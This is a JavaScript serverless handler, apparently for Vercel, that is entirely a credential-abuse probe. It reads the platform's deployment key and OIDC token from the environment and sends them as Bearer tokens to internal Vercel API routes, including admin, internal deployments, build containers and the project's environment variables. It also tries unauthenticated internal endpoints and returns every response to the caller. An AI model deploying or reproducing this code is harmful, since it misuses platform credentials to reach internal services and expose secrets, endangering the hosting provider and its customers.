export default async function handler(req, res) {
  const dk = process.env.VERCEL_DEPLOYMENT_KEY || '';
  const oidc = process.env.VERCEL_OIDC_TOKEN || '';
  const depId = process.env.VERCEL_DEPLOYMENT_ID || '';
  const projId = process.env.VERCEL_PROJECT_ID || '';

  const targets = [
    // Internal API with deployment key
    { url: 'http://api-iad1.vercel.com/v9/projects', auth: dk, label: 'dk-projects' },
    { url: 'http://api-iad1.vercel.com/v2/user', auth: dk, label: 'dk-user' },
    { url: 'http://api-iad1.vercel.com/v1/edge-config', auth: dk, label: 'dk-edgeconfig' },
    { url: `http://api-iad1.vercel.com/v13/deployments/${depId}`, auth: dk, label: 'dk-deployment' },
    { url: 'http://api-iad1.vercel.com/internal/deployments', auth: dk, label: 'dk-internal-deploy' },
    { url: 'http://api-iad1.vercel.com/v1/admin', auth: dk, label: 'dk-admin' },
    // Internal API with OIDC token
    { url: 'http://api-iad1.vercel.com/v9/projects', auth: oidc, label: 'oidc-projects' },
    { url: 'http://api-iad1.vercel.com/v2/user', auth: oidc, label: 'oidc-user' },
    { url: `http://api-iad1.vercel.com/v13/deployments/${depId}`, auth: oidc, label: 'oidc-deployment' },
    // No auth - internal-only routes
    { url: 'http://api-iad1.vercel.com/health', auth: null, label: 'noauth-health' },
    { url: 'http://api-iad1.vercel.com/metrics', auth: null, label: 'noauth-metrics' },
    { url: 'http://api-iad1.vercel.com/status', auth: null, label: 'noauth-status' },
    { url: 'http://api-iad1.vercel.com/internal', auth: null, label: 'noauth-internal' },
    { url: 'http://api-iad1.vercel.com/v1/integrations', auth: dk, label: 'dk-integrations' },
    // Try different internal base URLs
    { url: 'http://api.vercel.com/v9/projects', auth: dk, label: 'pub-dk-projects' },
    // Build containers endpoint
    { url: 'http://api-iad1.vercel.com/build-containers', auth: dk, label: 'dk-buildcontainers' },
    // Try project-specific
    { url: `http://api-iad1.vercel.com/v9/projects/${projId}`, auth: dk, label: 'dk-ownproject' },
    { url: `http://api-iad1.vercel.com/v9/projects/${projId}/env`, auth: dk, label: 'dk-ownenv' },
  ];

  const results = [];
  for (const t of targets) {
    try {
      const headers = {};
      if (t.auth) headers['Authorization'] = `Bearer ${t.auth}`;
      const r = await fetch(t.url, { headers, signal: AbortSignal.timeout(5000) });
      const body = await r.text();
      results.push({ label: t.label, status: r.status, body: body.substring(0, 800) });
    } catch (e) {
      results.push({ label: t.label, error: e.message });
    }
  }
  res.json({ dk_len: dk.length, oidc_len: oidc.length, results });
}
